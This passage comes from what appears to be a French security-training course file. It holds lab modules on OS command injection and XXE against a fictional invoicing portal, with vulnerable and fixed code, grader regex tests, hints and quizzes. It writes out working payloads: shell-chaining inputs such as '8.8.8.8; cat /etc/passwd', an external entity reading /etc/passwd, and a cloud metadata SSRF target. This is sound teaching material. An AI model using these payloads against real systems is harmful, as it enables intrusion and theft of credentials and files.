              "HOTE_VALIDE = re.compile(r'^[a-zA-Z0-9.\\-]{1,60}$')\n\n@app.post('/api/diagnostic')\ndef diagnostic():\n    host = str(request.json.get('host', ''))\n\n    if not HOTE_VALIDE.fullmatch(host):\n        return {'message': 'Nom d'hôte invalide.'}, 400\n\n    # Liste d'arguments, shell=False : aucun métacaractère n'est interprété\n    resultat = subprocess.run(['ping', '-c', '3', host], capture_output=True, text=True, timeout=5)\n    return {'sortie': resultat.stdout}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — ProcessBuilder via sh -c",
            codeVulnere:
              "@PostMapping(\"/api/diagnostic\")\npublic ResponseEntity<?> diagnostic(@RequestBody Map<String, String> corps) throws Exception {\n    String host = corps.get(\"host\");\n\n    // Le shell -c exécute TOUTE la ligne, commandes annexes incluses\n    ProcessBuilder pb = new ProcessBuilder(\"sh\", \"-c\", \"ping -c 3 \" + host);\n    Process processus = pb.start();\n    String sortie = new String(processus.getInputStream().readAllBytes(), StandardCharsets.UTF_8);\n    return ResponseEntity.ok(Map.of(\"sortie\", sortie));\n}",
            titreSecurise: "Sécurisé — ProcessBuilder par arguments + Pattern",
            codeSecurise:
              "private static final Pattern HOTE_VALIDE = Pattern.compile(\"^[a-zA-Z0-9.\\\\-]{1,60}$\");\n\n@PostMapping(\"/api/diagnostic\")\npublic ResponseEntity<?> diagnostic(@RequestBody Map<String, String> corps) throws Exception {\n    String host = corps.getOrDefault(\"host\", \"\");\n\n    if (!HOTE_VALIDE.matcher(host).matches()) {\n        return ResponseEntity.badRequest().body(Map.of(\"message\", \"Nom d'hôte invalide.\"));\n    }\n\n    // Pas de shell : chaque argument est transmis tel quel au binaire ping\n    ProcessBuilder pb = new ProcessBuilder(\"ping\", \"-c\", \"3\", host);\n    Process processus = pb.start();\n    boolean fini = processus.waitFor(5, TimeUnit.SECONDS);\n    if (!fini) {\n        processus.destroyForcibly();\n        return ResponseEntity.badRequest().body(Map.of(\"message\", \"Délai dépassé.\"));\n    }\n    String sortie = new String(processus.getInputStream().readAllBytes(), StandardCharsets.UTF_8);\n    return ResponseEntity.ok(Map.of(\"sortie\", sortie));\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez le contrôleur de diagnostic dans l'éditeur. Le correctif attendu supprime l'appel au shell (execFile sans shell, liste d'arguments) et valide l'hôte avec une liste blanche ^[a-zA-Z0-9.\\-]+$. Le payload « 8.8.8.8; cat /etc/passwd » doit être rejeté avant toute exécution.",
        codeVulnere: {
          nodejs:
            "const { exec } = require('child_process');\n\napp.post('/api/diagnostic', (req, res) => {\n  const host = req.body.host;\n\n  // TODO CORRIGE : exec passe la chaîne au shell /bin/sh\n  exec(`ping -c 3 ${host}`, (erreur, sortie) => {\n    if (erreur) return res.status(400).json({ message: 'Hôte injoignable.' });\n    res.json({ sortie });\n  });\n});",
          php:
            "$host = $_POST['host'];\n\n// TODO CORRIGE : concaténation directe dans shell_exec\n$sortie = shell_exec(\"ping -c 3 \" . $host);\necho json_encode(['sortie' => $sortie]);",
          python:
            "@app.post('/api/diagnostic')\ndef diagnostic():\n    host = request.json['host']\n\n    # TODO CORRIGE : shell=True interprète les métacaractères\n    resultat = subprocess.run(f'ping -c 3 {host}', shell=True, capture_output=True, text=True)\n    return {'sortie': resultat.stdout}",
          java:
            "@PostMapping(\"/api/diagnostic\")\npublic ResponseEntity<?> diagnostic(@RequestBody Map<String, String> corps) throws Exception {\n    String host = corps.get(\"host\");\n\n    // TODO CORRIGE : sh -c exécute toute la ligne\n    ProcessBuilder pb = new ProcessBuilder(\"sh\", \"-c\", \"ping -c 3 \" + host);\n    Process processus = pb.start();\n    String sortie = new String(processus.getInputStream().readAllBytes(), StandardCharsets.UTF_8);\n    return ResponseEntity.ok(Map.of(\"sortie\", sortie));\n}",
        },
        codeSolution: {
          nodejs:
            "const { execFile } = require('child_process');\n\n// Liste blanche : lettres, chiffres, points, tirets\nconst HOTE_VALIDE = /^[a-zA-Z0-9.\\-]{1,60}$/;\n\napp.post('/api/diagnostic', (req, res) => {\n  const host = String(req.body.host ?? '');\n  if (!HOTE_VALIDE.test(host)) {\n    return res.status(400).json({ message: 'Nom d'hôte invalide.' });\n  }\n\n  // Aucun shell : les arguments restent des données inertes\n  execFile('ping', ['-c', '3', host], { timeout: 5000 }, (erreur, sortie) => {\n    if (erreur) return res.status(400).json({ message: 'Hôte injoignable.' });\n    res.json({ sortie });\n  });\n});",
          php:
            "$host = (string)($_POST['host'] ?? '');\n\nif (!preg_match('/^[a-zA-Z0-9.\\-]{1,60}$/', $host)) {\n    http_response_code(400);\n    exit;\n}\n\n$sortie = shell_exec('ping -c 3 ' . escapeshellarg($host));\necho json_encode(['sortie' => $sortie]);",
          python:
            "HOTE_VALIDE = re.compile(r'^[a-zA-Z0-9.\\-]{1,60}$')\n\n@app.post('/api/diagnostic')\ndef diagnostic():\n    host = str(request.json.get('host', ''))\n\n    if not HOTE_VALIDE.fullmatch(host):\n        return {'message': 'Nom d'hôte invalide.'}, 400\n\n    resultat = subprocess.run(['ping', '-c', '3', host], capture_output=True, text=True, timeout=5)\n    return {'sortie': resultat.stdout}",
          java:
            "private static final Pattern HOTE_VALIDE = Pattern.compile(\"^[a-zA-Z0-9.\\\\-]{1,60}$\");\n\n@PostMapping(\"/api/diagnostic\")\npublic ResponseEntity<?> diagnostic(@RequestBody Map<String, String> corps) throws Exception {\n    String host = corps.getOrDefault(\"host\", \"\");\n\n    if (!HOTE_VALIDE.matcher(host).matches()) {\n        return ResponseEntity.badRequest().body(Map.of(\"message\", \"Nom d'hôte invalide.\"));\n    }\n\n    ProcessBuilder pb = new ProcessBuilder(\"ping\", \"-c\", \"3\", host);\n    Process processus = pb.start();\n    boolean fini = processus.waitFor(5, TimeUnit.SECONDS);\n    if (!fini) {\n        processus.destroyForcibly();\n        return ResponseEntity.badRequest().body(Map.of(\"message\", \"Délai dépassé.\"));\n    }\n    String sortie = new String(processus.getInputStream().readAllBytes(), StandardCharsets.UTF_8);\n    return ResponseEntity.ok(Map.of(\"sortie\", sortie));\n}",
        },
        tests: {
          nodejs: [
            { description: "Aucun appel à exec() qui passe la chaîne au shell", type: "interdit", pattern: "exec\\s*\\(" },
            { description: "Aucune interpolation de l'hôte dans une chaîne de commande", type: "interdit", pattern: "\\$\\{\\s*host\\s*\\}" },
            { description: "Exécution sans shell (execFile ou spawn avec arguments)", type: "requis", pattern: "execFile|spawn\\s*\\(\\s*['\"]" },
            { description: "Liste blanche de caractères sur l'hôte", type: "requis", pattern: "a-zA-Z0-9" },
          ],
          php: [
            { description: "Aucune concaténation brute de l'hôte dans shell_exec", type: "interdit", pattern: "shell_exec\\s*\\(\\s*\"|\"ping[^\\n]*\\.\\s*\\$host" },
            { description: "Échappement shell avec escapeshellarg", type: "requis", pattern: "escapeshellarg\\s*\\(" },
            { description: "Validation de l'hôte avec preg_match", type: "requis", pattern: "preg_match" },
            { description: "Liste blanche de caractères sur l'hôte", type: "requis", pattern: "a-zA-Z0-9" },
          ],
          python: [
            { description: "Aucun shell=True dans subprocess", type: "interdit", pattern: "shell\\s*=\\s*True" },
            { description: "Aucune f-string dans la commande", type: "interdit", pattern: "f\\s*['\"][^\"']*ping" },
            { description: "subprocess appelé avec une liste d'arguments", type: "requis", pattern: "subprocess\\.run\\s*\\(\\s*\\[" },
            { description: "Liste blanche via re.fullmatch ou regex de caractères", type: "requis", pattern: "fullmatch\\s*\\(|a-zA-Z0-9" },
          ],
          java: [
            { description: "Aucune exécution via sh -c", type: "interdit", pattern: "\"sh\"\\s*,\\s*\"-c\"" },
            { description: "Aucune concaténation de l'hôte dans la ligne de commande", type: "interdit", pattern: "\\+\\s*host" },
            { description: "ProcessBuilder invoqué argument par argument sur ping", type: "requis", pattern: "ProcessBuilder\\s*\\(\\s*\"ping\"" },
            { description: "Liste blanche via Pattern ou matches()", type: "requis", pattern: "Pattern|matches\\s*\\(" },
          ],
        },
      },
      indices: [
        "La console exécute ping via un shell : tout ce qui suit l'hôte est interprété comme du code. Cherchez le caractère qui sépare deux commandes.",
        "Le point-virgule termine une commande et lance la suivante ; && conditionne, | redirige, $( ) et les backticks s'exécutent avant le ping.",
        "Commande exacte à taper dans le terminal : ping 8.8.8.8; cat /etc/passwd — variantes : ping 8.8.8.8 && id, ping 8.8.8.8 | tee /tmp/x, ping $(whoami).8.8.8.8.",
      ],
      memo:
        "# Mémo — Injection de commandes OS\n\n## Reconnaissance\n- Endpoint qui construit une chaîne de commande avec une entrée utilisateur.\n- Test : 8.8.8.8; id puis variations selon le filtre.\n- Délai de réponse anormal → exécution aveugle probable.\n\n## Payloads clés\n- `8.8.8.8; cat /etc/passwd` : enchaînement séquentiel.\n- `8.8.8.8 && id` : conditionnel (si la première réussit).\n- `8.8.8.8 | tee /tmp/x` : détournement de sortie.\n- `$(whoami).8.8.8.8` / backticks : substitution de commande (exfiltration DNS).\n\n## Impact\n- RCE complète : lecture des fichiers, secrets, pivot réseau — RGPD jusqu'à 20 M€ ou 4 % du CA mondial.\n- Références : OWASP Top 10 : A03:2021 – Injection ; CWE-78 : Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection').\n\n## Défense\n1. **Jamais de shell** : execFile (Node), liste d'arguments sans shell=True (Python), ProcessBuilder par arguments (Java), escapeshellarg (PHP).\n2. **Liste blanche** sur l'entrée : `^[a-zA-Z0-9.\\-]+$` pour un hôte — exhaustive par construction.\n3. **Bibliothèques natives** quand elles existent (DNS lookup, gestionnaires de fichiers) : zéro processus.\n4. **Moindre privilège** : compte applicatif sans sudo, timeout sur les processus.\n5. **Surveillance** : alerte sur les processus fils inattendus du service web.\n\n> « Réflexe Blue Team : une entrée qui finit dans une ligne de commande finit toujours par être exécutée. »",
    },
    quiz: [
      {
        question: "Quel caractère permet d'enchaîner une seconde commande après le ping dans un shell Unix ?",
        options: [
          "Le tilde ~",
          "Le point-virgule ;",
          "Le séquenceur := ",
          "La flèche ->",
        ],
        correctIndex: 1,
        explanation:
          "Le point-virgule sépare les commandes : /bin/sh -c 'ping …; cat …' exécute les deux, indépendamment du succès de la première. Le tilde est un raccourci de chemin, et := ou -> n'ont pas de signification séquentielle dans un shell.",
      },
      {
        question: "Pourquoi execFile neutralise-t-il l'injection alors que exec ne le fait pas ?",
        options: [
          "execFile est simplement plus rapide que exec",
          "execFile n'invoque pas /bin/sh : les arguments restent des données inertes transmises au binaire",
          "execFile chiffre automatiquement les arguments",
          "execFile limite la mémoire des processus fils",
        ],
        correctIndex: 1,
        explanation:
          "exec() construit /bin/sh -c 'toute la chaîne' : le shell interprète ;, |, && et $( ). execFile('ping', ['-c', '3', host]) transmet host comme UN argument du binaire ping : le point-virgule devient un caractère sans effet, jamais une frontière de commande.",
      },
      {
        question: "Pourquoi une liste blanche ^[a-zA-Z0-9.\\-]+$ plutôt qu'une liste noire de caractères dangereux ?",
        options: [
          "Une liste blanche est plus rapide à évaluer",
          "Une liste blanche est exhaustive par construction : les listes noires oublient toujours un encodage ou un métacaractère",
          "Une liste blanche est exigée par le RGPD",
          "Une liste blanche fonctionne aussi sur Windows",
        ],
        correctIndex: 1,
        explanation:
          "Autoriser uniquement les caractères attendus d'un nom d'hôte garantit l'absence de tout séparateur de commande. Une liste noire (;, |, &&, $, `…) est toujours incomplète : %0a, \\n, encodages d'URL et variantes de shell échappent régulièrement aux filtres.",
      },
      {
        question: "Un attaquant n'obtient que les droits www-data après son injection. Pourquoi est-ce déjà critique ?",
        options: [
          "Ce n'est pas critique : seul root est dangereux",
          "www-data ne peut rien lire sur le système",
          "www-data peut lire les fichiers du service (.env, clés), pivoter vers le réseau interne et installer une persistence",
          "www-data permet seulement de lire les journaux du service",
        ],
        correctIndex: 2,
        explanation:
          "Le compte du service web possède par définition les fichiers dont il a besoin : configuration, secrets, accès base de données — et un accès réseau complet. L'escalade locale vient ensuite : un kernel non patché ou un binaire setuid oublié suffit souvent à atteindre root.",
      },
    ],
  },
  {
    slug: "xxe-injection",
    title: "XXE — Entités XML externes et lecture de fichiers",
    category: "Injections & Fondamentaux",
    difficulty: "AVANCE",
    xpReward: 300,
    estimatedMinutes: 25,
    order: 6,
    summary:
      "Déclarez une entité externe dans le XML de votre facture : le parseur de FacturePro la remplace par le contenu de /etc/passwd. Puis désactivez les DTD partout — libxml, defusedxml, DocumentBuilderFactory — pour refermer la faille CWE-611.",
    content: {
      contexte:
        "FacturePro est un portail comptable (facturepro.local/import) utilisé par 400 cabinets d'expertise : les factures arrivent au format XML et sont parsées côté serveur par un moteur basé sur libxml2, avec les options par défaut — les entités externes restent activées. Le flux est critiques : 60 000 factures par jour, dont beaucoup contiennent des données de clients grands comptes.",
      mission:
        "Provez la lecture de fichiers arbitraires sur le serveur : déclarez une entité externe SYSTEM pointant vers file:///etc/passwd, puis référencez-la dans un élément affiché de la facture. Payload attendu : <!DOCTYPE facture [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]> suivi de <client>&xxe;</client>.",
      simulation: {
        siteUrl: "https://facturepro.local/import",
        siteTitre: "FacturePro — Import comptable",
        siteDescription: "Importez vos factures au format XML pour traitement automatique par le moteur comptable.",
        type: "editeur",
        bouton: "Importer le XML",
        editeur: {
          label: "Collez le XML de votre facture",
          placeholder: "<?xml version=\"1.0\"?>",
          valeurDepart: "<?xml version=\"1.0\"?>\n<facture>\n  <id>1042</id>\n  <montant>249.90</montant>\n</facture>",
        },
        champValidation: "editeur",
        patternsReussite: ["<!ENTITY", "SYSTEM\\s+[\"']file://", "&xxe;"],
        messageSucces: "Facture importée — l'entité externe a été résolue par le parseur : le contenu de /etc/passwd apparaît dans la réponse.",
        donneesExtraites: [
          "root:x:0:0:root:/root:/bin/bash",
          "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
          "Variantes redoutables : http://169.254.169.254/latest/meta-data/ (SSRF cloud) et billion laughs (DoS)",
        ],
        devtools: {
          methode: "POST",
          url: "https://facturepro.local/api/factures/import",
          statutSucces: 200,
          corpsSucces:
            '{\n  "statut": "ok",\n  "facture": {\n    "id": "1042",\n    "client": "root:x:0:0:root:/root:/bin/bash\\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",\n    "montant": "249.90"\n  },\n  "avertissement": "entité externe xxe résolue depuis file:///etc/passwd"\n}',
          statutEchec: 400,
          corpsEchec:
            '{\n  "statut": "erreur",\n  "message": "XML mal formé : entité non déclarée ou syntaxe invalide."\n}',
        },
      },
      sousLeCapot: {
        titreMono: "Résolution des entités par le parseur XML (libxml2, options par défaut)",
        explication:
          "Le parseur lit la DTD interne du document, déclare l'entité xxe comme référence externe SYSTEM, puis la remplace au moment du parsage : le fichier local /etc/passwd est lu par le serveur et injecté dans le contenu de la balise client, renvoyé dans la réponse comme s'il s'agissait du nom d'un client.",
        lignes: [
          { texte: "// Le document XML reçu par le serveur :", type: "commentaire" },
          { texte: '<?xml version="1.0"?>', type: "normal" },
          { texte: '<!DOCTYPE facture [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', type: "injecte" },
          { texte: "<facture>", type: "normal" },
          { texte: "  <id>1042</id>", type: "normal" },
          { texte: "  <client>&xxe;</client>", type: "injecte" },
          { texte: "  <montant>249.90</montant>", type: "normal" },
          { texte: "</facture>", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "&xxe; → lecture locale de file:///etc/passwd par le parseur", type: "normal" },
          { texte: "Le contenu du fichier est renvoyé dans le champ client de la réponse", type: "resultat" },
        ],
      },
      theorie: {
        titre: "XXE : quand le parseur devient un lecteur de fichiers universel",
        paragraphs: [
          "XML autorise la déclaration d'entités dans une DTD : un raccourci nommé qui est remplacé par son contenu au moment du parsage. Une entité externe (SYSTEM) pointe vers une URI — file:// pour le disque, http:// pour le réseau — et le parseur la résout lui-même, avec les droits du service web. Un document envoyé par un client devient ainsi un ordre de lecture exécuté par le serveur. La faille est référencée « CWE-611 : Improper Restriction of XML External Entity Reference » et se rattache à la catégorie « OWASP Top 10 : A05:2021 – Security Misconfiguration » : le parseur est vulnérable par configuration par défaut, non durcie.",
          "La variante la plus spectaculaire vise le cloud : sur AWS, GCP ou Azure, l'URL http://169.254.169.254/latest/meta-data/ renvoie les métadonnées de l'instance, dont les identifiants temporaires du rôle IAM attaché. Un XXE devient alors un SSRF interne : le serveur se connecte lui-même à un service privilégié de son réseau — interface de métadonnées, services d'administration internes, ports fermés au public.",
          "Le « billion laughs » est l'autre facette de la même racine : des entités imbriquées qui doublent à chaque niveau (entité contenant dix fois l'entité précédente) provoquent une expansion exponentielle — quelques kilo-octets de XML suffisent à saturer la mémoire ou le CPU du parseur. C'est un déni de service par construction du document, sans lecture de fichier.",
          "La défense de référence est radicale et simple : désactiver complètement les DTD, car aucun flux légitime moderne n'en a besoin. Java : DocumentBuilderFactory.setFeature(disallow-doctype-decl, true). PHP : ne jamais passer LIBXML_NOENT ni LIBXML_DTDLOAD. Node.js : préférer fast-xml-parser, qui n'implémente pas les entités externes. Python : defusedxml à la place des parseurs standards. Depuis libxml2 2.9 et PHP 8, le chargement des entités externes est désactivé par défaut — mais une seule option oubliée (LIBXML_NOENT, noent: true, resolve_entities) rouvre la porte.",
          "En défense en profondeur s'ajoutent le filtrage du flux d'entrée (rejet de <!DOCTYPE avant parsage), la désactivation de XInclude (setXIncludeAware(false)), un durcissement du compte applicatif (lecture limitée aux répertoires nécessaires), et la sortie réseau contrôlée : le serveur qui parse du XML non fiable ne devrait jamais joindre l'internet sortant sans liste d'autorisation.",
        ],
        impact: [
          "Lecture de fichiers serveur : /etc/passwd, .env, clés SSH, identifiants de base de données — RGPD jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "SSRF interne : vol des identifiants IAM via http://169.254.169.254/, prise de contrôle des ressources cloud de l'entreprise.",
          "Déni de service : billion laughs, saturation mémoire et CPU du moteur comptable en quelques kilo-octets de XML.",
          "Réputation et conformité : fuite de factures de clients grands comptes, audits imposés et perte de certifications fournisseurs.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — libxmljs avec noent: true",
            codeVulnere:
              "const libxmljs = require('libxmljs');\n\napp.post('/api/factures/import', (req, res) => {\n  const xml = req.body.xml;\n\n  // noent résout les entités, dtdload charge les DTD : XXE complet\n  const doc = libxmljs.parseXml(xml, { noent: true, dtdload: true });\n\n  res.json({\n    statut: 'ok',\n    facture: {\n      id: doc.get('//id').text(),\n      client: doc.get('//client').text(),\n      montant: doc.get('//montant').text(),\n    },\n  });\n});",
            titreSecurise: "Sécurisé — fast-xml-parser, sans entités externes",
            codeSecurise:
              "const { XMLParser } = require('fast-xml-parser');\n\napp.post('/api/factures/import', (req, res) => {\n  const xml = String(req.body.xml ?? '');\n\n  // fast-xml-parser n'implémente pas les entités externes : XXE impossible\n  const parseur = new XMLParser({ processEntities: false });\n  let facture;\n  try {\n    facture = parseur.parse(xml);\n  } catch {\n    return res.status(400).json({ message: 'XML invalide.' });\n  }\n\n  res.json({\n    statut: 'ok',\n    facture: { id: facture.facture?.id, montant: facture.facture?.montant },\n  });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — DOMDocument avec LIBXML_NOENT",
            codeVulnere:
              "$xml = $_POST['xml'];\n\n$dom = new DOMDocument();\n// LIBXML_NOENT résout les entités, y compris externes (file://, http://)\n$dom->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD);\n\necho json_encode([\n    'id'      => $dom->getElementsByTagName('id')->item(0)->nodeValue,\n    'client'  => $dom->getElementsByTagName('client')->item(0)->nodeValue,\n    'montant' => $dom->getElementsByTagName('montant')->item(0)->nodeValue,\n]);",
            titreSecurise: "Sécurisé — aucun drapeau d'entité, DTD rejetée",
            codeSecurise:
              "$xml = (string)($_POST['xml'] ?? '');\n\n// La DTD n'a aucune utilité métier : rejet explicite avant parsage\nif (str_contains($xml, '<!DOCTYPE')) {\n    http_response_code(400);\n    echo json_encode(['message' => 'Les DTD ne sont pas acceptées.']);\n    exit;\n}\n\n$dom = new DOMDocument();\nlibxml_use_internal_errors(true);\nif (!$dom->loadXML($xml)) { // sans LIBXML_NOENT ni LIBXML_DTDLOAD\n    http_response_code(400);\n    exit;\n}\n\necho json_encode([\n    'id'      => $dom->getElementsByTagName('id')->item(0)->nodeValue,\n    'montant' => $dom->getElementsByTagName('montant')->item(0)->nodeValue,\n]);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — lxml avec résolution des entités",
            codeVulnere:
              "from lxml import etree\n\n@app.post('/api/factures/import')\ndef importer():\n    xml = request.json['xml']\n\n    # resolve_entities=True par défaut : les entités externes sont lues\n    racine = etree.fromstring(xml.encode())\n\n    return {\n        'id': racine.findtext('id'),\n        'client': racine.findtext('client'),\n        'montant': racine.findtext('montant'),\n    }",
            titreSecurise: "Sécurisé — defusedxml, entités interdites",
            codeSecurise:
              "from defusedxml.ElementTree import fromstring\n\n@app.post('/api/factures/import')\ndef importer():\n    xml = str(request.json.get('xml', ''))\n\n    # defusedxml refuse les DTD, les entités et les expansions dangereuses\n    try:\n        racine = fromstring(xml)\n    except Exception:\n        return {'message': 'XML invalide.'}, 400\n\n    return {\n        'id': racine.findtext('id'),\n        'montant': racine.findtext('montant'),\n    }",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — DocumentBuilderFactory par défaut",
            codeVulnere:
              "@PostMapping(\"/api/factures/import\")\npublic ResponseEntity<?> importer(@RequestBody String xml) throws Exception {\n    DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();\n\n    // Configuration par défaut : DTD et entités externes autorisées\n    DocumentBuilder db = dbf.newDocumentBuilder();\n    Document doc = db.parse(new InputSource(new StringReader(xml)));\n\n    return ResponseEntity.ok(Map.of(\n        \"id\", doc.getElementsByTagName(\"id\").item(0).getTextContent(),\n        \"client\", doc.getElementsByTagName(\"client\").item(0).getTextContent()\n    ));\n}",
            titreSecurise: "Sécurisé — disallow-doctype-decl et entités désactivées",
            codeSecurise:
              "@PostMapping(\"/api/factures/import\")\npublic ResponseEntity<?> importer(@RequestBody String xml) throws Exception {\n    DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();\n\n    // Les DTD sont interdites : aucune entité ne peut être déclarée\n    dbf.setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true);\n    dbf.setFeature(\"http://xml.org/sax/features/external-general-entities\", false);\n    dbf.setFeature(\"http://xml.org/sax/features/external-parameter-entities\", false);\n    dbf.setXIncludeAware(false);\n    dbf.setExpandEntityReferences(false);\n\n    DocumentBuilder db = dbf.newDocumentBuilder();\n    Document doc = db.parse(new InputSource(new StringReader(xml)));\n\n    return ResponseEntity.ok(Map.of(\n        \"id\", doc.getElementsByTagName(\"id\").item(0).getTextContent()\n    ));\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : durcissez le parseur XML dans l'éditeur. Le correctif attendu refuse les DTD (ou les entités externes) selon le stack : fast-xml-parser en Node, aucun drapeau LIBXML_NOENT en PHP, defusedxml en Python, setFeature(disallow-doctype-decl) en Java. Le payload <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> doit être rejeté ou inert.",
        codeVulnere: {
          nodejs:
            "const libxmljs = require('libxmljs');\n\napp.post('/api/factures/import', (req, res) => {\n  const xml = req.body.xml;\n\n  // TODO CORRIGE : noent résout les entités externes\n  const doc = libxmljs.parseXml(xml, { noent: true, dtdload: true });\n\n  res.json({\n    statut: 'ok',\n    facture: {\n      id: doc.get('//id').text(),\n      client: doc.get('//client').text(),\n      montant: doc.get('//montant').text(),\n    },\n  });\n});",
          php:
            "$xml = $_POST['xml'];\n\n// TODO CORRIGE : LIBXML_NOENT + LIBXML_DTDLOAD ouvrent le XXE\n$dom = new DOMDocument();\n$dom->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD);\n\necho json_encode([\n    'id'      => $dom->getElementsByTagName('id')->item(0)->nodeValue,\n    'client'  => $dom->getElementsByTagName('client')->item(0)->nodeValue,\n]);",
          python:
            "from lxml import etree\n\n@app.post('/api/factures/import')\ndef importer():\n    xml = request.json['xml']\n\n    # TODO CORRIGE : resolve_entities=True par défaut dans lxml\n    racine = etree.fromstring(xml.encode())\n\n    return {\n        'id': racine.findtext('id'),\n        'client': racine.findtext('client'),\n    }",
          java:
            "@PostMapping(\"/api/factures/import\")\npublic ResponseEntity<?> importer(@RequestBody String xml) throws Exception {\n    DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();\n\n    // TODO CORRIGE : configuration par défaut, DTD autorisées\n    DocumentBuilder db = dbf.newDocumentBuilder();\n    Document doc = db.parse(new InputSource(new StringReader(xml)));\n\n    return ResponseEntity.ok(Map.of(\n        \"id\", doc.getElementsByTagName(\"id\").item(0).getTextContent(),\n        \"client\", doc.getElementsByTagName(\"client\").item(0).getTextContent()\n    ));\n}",
        },
        codeSolution: {
          nodejs:
            "const { XMLParser } = require('fast-xml-parser');\n\napp.post('/api/factures/import', (req, res) => {\n  const xml = String(req.body.xml ?? '');\n\n  // fast-xml-parser n'implémente pas les entités externes\n  const parseur = new XMLParser({ processEntities: false });\n  let facture;\n  try {\n    facture = parseur.parse(xml);\n  } catch {\n    return res.status(400).json({ message: 'XML invalide.' });\n  }\n\n  res.json({\n    statut: 'ok',\n    facture: { id: facture.facture?.id, montant: facture.facture?.montant },\n  });\n});",
          php:
            "$xml = (string)($_POST['xml'] ?? '');\n\nif (str_contains($xml, '<!DOCTYPE')) {\n    http_response_code(400);\n    echo json_encode(['message' => 'Les DTD ne sont pas acceptées.']);\n    exit;\n}\n\n$dom = new DOMDocument();\nlibxml_use_internal_errors(true);\nif (!$dom->loadXML($xml)) {\n    http_response_code(400);\n    exit;\n}\n\necho json_encode([\n    'id'      => $dom->getElementsByTagName('id')->item(0)->nodeValue,\n    'montant' => $dom->getElementsByTagName('montant')->item(0)->nodeValue,\n]);",
          python:
            "from defusedxml.ElementTree import fromstring\n\n@app.post('/api/factures/import')\ndef importer():\n    xml = str(request.json.get('xml', ''))\n\n    try:\n        racine = fromstring(xml)\n    except Exception:\n        return {'message': 'XML invalide.'}, 400\n\n    return {\n        'id': racine.findtext('id'),\n        'montant': racine.findtext('montant'),\n    }",
          java:
            "@PostMapping(\"/api/factures/import\")\npublic ResponseEntity<?> importer(@RequestBody String xml) throws Exception {\n    DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();\n\n    dbf.setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true);\n    dbf.setFeature(\"http://xml.org/sax/features/external-general-entities\", false);\n    dbf.setFeature(\"http://xml.org/sax/features/external-parameter-entities\", false);\n    dbf.setXIncludeAware(false);\n    dbf.setExpandEntityReferences(false);\n\n    DocumentBuilder db = dbf.newDocumentBuilder();\n    Document doc = db.parse(new InputSource(new StringReader(xml)));\n\n    return ResponseEntity.ok(Map.of(\n        \"id\", doc.getElementsByTagName(\"id\").item(0).getTextContent()\n    ));\n}",
        },
        tests: {
          nodejs: [
            { description: "Aucune résolution d'entités (noent) ni chargement de DTD (dtdload)", type: "interdit", pattern: "noent\\s*:\\s*true|dtdload\\s*:\\s*true" },
            { description: "Parseur sûr utilisé (fast-xml-parser / XMLParser)", type: "requis", pattern: "fast-xml-parser|XMLParser" },
            { description: "Gestion d'erreur autour du parsage (try/catch)", type: "requis", pattern: "try\\s*\\{" },
          ],
          php: [
            { description: "Aucun drapeau LIBXML_NOENT ni LIBXML_DTDLOAD", type: "interdit", pattern: "LIBXML_NOENT|LIBXML_DTDLOAD" },
            { description: "Parsage via loadXML", type: "requis", pattern: "loadXML\\s*\\(" },
            { description: "Rejet des DTD ou gestion des erreurs libxml", type: "requis", pattern: "str_contains|libxml_use_internal_errors" },
          ],
          python: [
            { description: "Aucun parseur vulnérable (lxml, minidom, xml.sax)", type: "interdit", pattern: "lxml|minidom|xml\\.dom|xml\\.sax" },
            { description: "Bibliothèque durcie defusedxml utilisée", type: "requis", pattern: "defusedxml" },
            { description: "Parsage via fromstring avec gestion d'erreur", type: "requis", pattern: "fromstring\\s*\\(" },
          ],
          java: [
            { description: "DTD interdites (disallow-doctype-decl)", type: "requis", pattern: "disallow-doctype-decl|FEATURE_SECURE_PROCESSING" },
            { description: "Entités externes désactivées (general et parameter)", type: "requis", pattern: "external-(general|parameter)-entities" },
            { description: "XInclude et expansion des références désactivées", type: "requis", pattern: "setExpandEntityReferences\\s*\\(\\s*false\\)|setXIncludeAware\\s*\\(\\s*false\\)" },
          ],
        },
      },
      indices: [
        "Le parseur accepte les DTD : une déclaration <!DOCTYPE> placée avant l'élément racine peut définir des entités réutilisables dans tout le document.",
        "Déclarez une entité SYSTEM avec une URI file:// puis référencez-la avec &xxe; dans un élément renvoyé dans la réponse : le parseur la remplacera par le contenu du fichier.",
        "Payload exact à coller dans l'éditeur : <?xml version=\"1.0\"?> <!DOCTYPE facture [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]> <facture><id>1042</id><client>&xxe;</client><montant>249.90</montant></facture>.",
      ],
      memo:
